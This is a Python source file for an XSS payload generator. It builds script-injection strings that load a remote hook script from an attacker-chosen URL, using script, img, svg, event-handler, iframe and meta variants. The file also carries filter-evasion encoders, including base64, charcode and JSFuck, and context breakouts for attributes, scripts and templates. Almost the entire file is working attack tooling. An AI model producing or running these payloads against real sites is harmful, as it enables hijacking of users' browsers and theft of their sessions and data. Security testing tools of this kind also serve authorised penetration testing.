import asyncio
import base64
import hashlib
import os
from urllib.parse import quote


class XssPayloadBuilder:

    VARIANTS = ("script", "img", "svg", "event", "iframe", "meta")

    def _loader_js(self, hook_url: str) -> str:
        return (
            f"var s=document.createElement('script');"
            f"s.src='{hook_url}';"
            f"document.body.appendChild(s);"
        )

    def _variant_script(self, hook_url: str, js: str) -> list[tuple[str, str]]:
        return [
            ("script-src", f'<script src="{hook_url}"></script>'),
            ("script-inline", f"<script>{js}</script>"),
        ]

    def _variant_img(self, hook_url: str, js: str) -> list[tuple[str, str]]:
        return [
            ("img-onerror", f'<img src=x onerror="{js}">'),
            ("img-onload", f'<img src="{hook_url}" onload="{js}">'),
        ]

    def _variant_svg(self, hook_url: str, js: str) -> list[tuple[str, str]]:
        return [
            ("svg-onload", f'<svg onload="{js}">'),
            ("svg-animate", f'<svg><animate onbegin="{js}" attributeName=x dur=1s>'),
        ]

    def _variant_event(self, hook_url: str, js: str) -> list[tuple[str, str]]:
        return [
            ("event-body-onload", f'<body onload="{js}">'),
            ("event-div-mouseover", f'<div onmouseover="{js}">hover</div>'),
            ("event-input-focus", f'<input onfocus="{js}" autofocus>'),
            ("event-details-toggle", f'<details open ontoggle="{js}"><summary>x</summary></details>'),
            ("event-marquee-start", f'<marquee onstart="{js}">'),
        ]

    def _variant_iframe(self, hook_url: str, js: str) -> list[tuple[str, str]]:
        encoded = quote(js)
        return [
            ("iframe-js", f'<iframe src="javascript:{encoded}">'),
            ("iframe-srcdoc", f'<iframe srcdoc="<script>{js}</script>">'),
        ]

    def _variant_meta(self, hook_url: str, js: str) -> list[tuple[str, str]]:
        encoded = quote(js)
        return [
            ("meta-refresh", f'<meta http-equiv="refresh" content="0;url=javascript:{encoded}">'),
        ]

    def _generate_variants(self, hook_url: str, variant: str, encoded_js: str | None = None) -> list[tuple[str, str]]:
        js = encoded_js or self._loader_js(hook_url)
        generators = {
            "script": self._variant_script,
            "img": self._variant_img,
            "svg": self._variant_svg,
            "event": self._variant_event,
            "iframe": self._variant_iframe,
            "meta": self._variant_meta,
        }
        if variant == "all":
            payloads = []
            for gen in generators.values():
                payloads.extend(gen(hook_url, js))
            return payloads
        gen = generators.get(variant)
        if not gen:
            raise ValueError(f"Unknown variant: {variant}. Use one of: {', '.join(generators)} or 'all'")
        return gen(hook_url, js)

    # -- encoding methods --

    def _encode_base64(self, payload: str) -> str:
        encoded = base64.b64encode(payload.encode()).decode()
        return f"eval(atob('{encoded}'))"

    def _encode_hex(self, payload: str) -> str:
        hex_chars = ",".join(f"0x{ord(c):02x}" for c in payload)
        return f"eval(String.fromCharCode({hex_chars}))"

    def _encode_charcode(self, payload: str) -> str:
        codes = ",".join(str(ord(c)) for c in payload)
        return f"eval(String.fromCharCode({codes}))"

    def _encode_unicode(self, payload: str) -> str:
        escaped = "".join(f"\\u{ord(c):04x}" for c in payload)
        return f'eval("{escaped}")'

    def _encode_url(self, payload: str) -> str:
        return quote(payload)

    def _encode_double_url(self, payload: str) -> str:
        return quote(quote(payload))

    def _encode_html_entity(self, payload: str) -> str:
        encoded = "".join(f"&#{ord(c)};" for c in payload)
        return encoded

    _ATTR_ONLY_VARIANTS = {"script", "iframe", "meta"}

    def _encode_jsfuck(self, payload: str) -> str:
        mapping = {
            'a': '(![]+[])[+!+[]]',
            'b': '([]+{})[+!+[]+!+[]]',
            'c': '([]+{})[+!+[]+!+[]+!+[]+!+[]+!+[]]',
            'd': '([][[]]+[])[+!+[]+!+[]]',
            'e': '(!![]+[])[+!+[]+!+[]+!+[]]',
            'f': '(![]+[])[+[]]',
            'g': '(+(!+[]+!+[]+!+[]+!+[]+!+[]+[+!+[]]))[(!![]+[])[+[]]+(!![]+[]+([][]))[+!+[]+!+[]+!+[]+!+[]+!+[]+!+[]]+([]+[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]+(!![]+[])[+[]]]()[+!+[]+!+[]+!+[]+!+[]+!+[]+!+[]]',
            'i': '([][[]]+[])[+!+[]+!+[]+!+[]+!+[]+!+[]]',
            'j': '([]+{})[+!+[]+!+[]+!+[]]',
            'l': '(![]+[])[+!+[]+!+[]]',
            'n': '([][[]]+[])[+!+[]]',
            'o': '([]+{})[+!+[]]',
            'r': '(!![]+[])[+!+[]]',
            's': '(![]+[])[+!+[]+!+[]+!+[]]',
            't': '(!![]+[])[+[]]',
            'u': '([][[]]+[])[+[]]',
        }
        parts = []
        for c in payload:
            if c in mapping:
                parts.append(mapping[c])
            else:
                parts.append(f'String.fromCharCode({ord(c)})')
        expr = '+'.join(parts)
        _f = '(![]+[])[+[]]'
        _i = '([][[]]+[])[+!+[]+!+[]+!+[]+!+[]+!+[]]'
        _l = '(![]+[])[+!+[]+!+[]]'
        _t = '(!![]+[])[+[]]'
        _e = '(!![]+[])[+!+[]+!+[]+!+[]]'
        _r = '(!![]+[])[+!+[]]'
        _c = '([]+{})[+!+[]+!+[]+!+[]+!+[]+!+[]]'
        _o = '([]+{})[+!+[]]'
        _n = '([][[]]+[])[+!+[]]'
        _s = '(![]+[])[+!+[]+!+[]+!+[]]'
        _u = '([][[]]+[])[+[]]'
        filt = f'{_f}+{_i}+{_l}+{_t}+{_e}+{_r}'
        ctor = f'{_c}+{_o}+{_n}+{_s}+{_t}+{_r}+{_u}+{_c}+{_t}+{_o}+{_r}'
        return f'[][{filt}][{ctor}]({expr})()'

    def _apply_encoding_chain(self, payload: str, chain: list[str]) -> str:
        encoders = {
            "base64": self._encode_base64,
            "hex": self._encode_hex,
            "charcode": self._encode_charcode,
            "unicode": self._encode_unicode,
            "url": self._encode_url,
            "double_url": self._encode_double_url,
            "html_entity": self._encode_html_entity,
            "jsfuck": self._encode_jsfuck,
        }
        for enc in chain:
            encoder = encoders.get(enc)
            if not encoder:
                raise ValueError(f"Unknown encoding: {enc}. Use one of: {', '.join(encoders)}")
            payload = encoder(payload)
        return payload

    # -- context wrappers --

    def _wrap_context(self, payload: str, context: str) -> str:
        if context == "attribute":
            return f'" onfocus="{payload}" autofocus="'
        elif context == "script":
            return f"';{payload}//"
        elif context == "template":
            return "{{constructor.constructor('" + payload + "')()}}"
        else:
            raise ValueError(f"Unknown context: {context}. Use: attribute, script, template")

    async def build(
        self,
        hook_url: str,
        output_dir: str,
        options: dict | None = None,
    ) -> dict:
        options = options or {}
        variant = options.get("variant", "all")
        encoding_chain = options.get("encoding_chain")
        context = options.get("context")
        filename = options.get("filename", "payloads.txt")

        js_loader = self._loader_js(hook_url)

        if encoding_chain:
            encoded_js = self._apply_encoding_chain(js_loader, encoding_chain)
        else:
            encoded_js = None

        payloads = self._generate_variants(hook_url, variant, encoded_js=encoded_js)

        html_entity_terminal = encoding_chain and encoding_chain[-1] == "html_entity"
        if html_entity_terminal:
            payloads = [
                (name, p) for name, p in payloads
                if not any(name.startswith(v) for v in self._ATTR_ONLY_VARIANTS)
            ]

        lines = []
        for name, payload in payloads:
            if context:
                payload = self._wrap_context(payload, context)
            lines.append(f"# {name}\n{payload}")

        content = "\n\n".join(lines) + "\n"

        os.makedirs(output_dir, exist_ok=True)
        output_path = os.path.join(output_dir, filename)
        with open(output_path, "w", encoding="utf-8") as f:
            f.write(content)

        return {
            "output": output_path,
            "hook_url": hook_url,
            "variant_count": len(payloads),
            "encoding_chain": encoding_chain,
            "context": context,
            "size": len(content),
            "hash": hashlib.sha256(content.encode()).hexdigest()[:16],
        }


async def main():
    import sys

    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <hook_url> [output_dir] [variant]")
        sys.exit(1)

    hook_url = sys.argv[1]
    output_dir = sys.argv[2] if len(sys.argv) > 2 else "./xss_output"
    variant = sys.argv[3] if len(sys.argv) > 3 else "all"

    builder = XssPayloadBuilder()
    result = await builder.build(hook_url, output_dir, options={"variant": variant})
    print(f"[+] XSS payloads generated: {result['output']}")
    print(f"    Variants: {result['variant_count']}")
    print(f"    Size: {result['size']} bytes")
    print(f"    Hash: {result['hash']}")


if __name__ == "__main__":
    asyncio.run(main())
